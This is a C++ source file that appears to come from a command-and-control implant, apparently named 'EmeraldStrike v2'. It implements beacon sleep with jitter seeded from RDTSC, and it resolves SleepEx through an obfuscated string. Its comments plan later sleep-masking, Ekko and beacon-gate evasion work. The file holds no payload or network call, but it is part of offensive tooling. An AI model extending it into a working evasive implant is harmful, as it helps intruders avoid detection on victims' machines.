// EmeraldStrike v2 — src/core/sleep.cc (W2: jittered alertable idle)
//
// Ported from docs/specs-v2/v1-reference/src/evasion/sleep.cc, trimmed to
// what the P1a loop needs: the do_sleep jitter computation (v1 computed
// jitter inline inside do_sleep — the mask/Ekko/beacon-gate machinery around
// it is P2+ and dropped here). Idle contract per P1a spec hard constraint
// #5: SleepEx(interval + jitter, TRUE) — alertable so APCs can land and the
// dwell point stays hookable. SleepEx is not in the INSTANCE Win32 table
// (headers are frozen), so it is resolved via GetProcAddress each call and
// falls back to Sleep.

#include "config.h"
#include "common.h"

typedef DWORD (WINAPI *fnSleepEx)(DWORD, BOOL);

VOID do_sleep(PINSTANCE inst, DWORD ms) {
    // Jitter (v1 evasion/sleep.cc do_sleep math, unchanged): RDTSC-seeded
    // offset within ±jitter/2 of the base interval.
    if (inst->Config.jitter > 0 && ms > 0) {
        LARGE_INTEGER counter;
        counter.QuadPart = __rdtsc();
        DWORD jitter_range = (ms * inst->Config.jitter) / 100;
        if (jitter_range > 0) {
            DWORD offset = counter.LowPart % jitter_range;
            ms = ms - jitter_range / 2 + offset;
        }
    }

    // Alertable wait. TODO(P1b): route through the sleepmask/beacon-gate
    // dispatch once the evasion stack lands (v1 FUNCTION_CALL shape).
    xstr(_sx, "SleepEx");
    fnSleepEx pSleepEx = (fnSleepEx)inst->Win32.GetProcAddress(
        (HMODULE)inst->Modules.Kernel32, _sx);
    if (pSleepEx)
        pSleepEx(ms, TRUE);
    else if (inst->Win32.Sleep)
        inst->Win32.Sleep(ms);
}
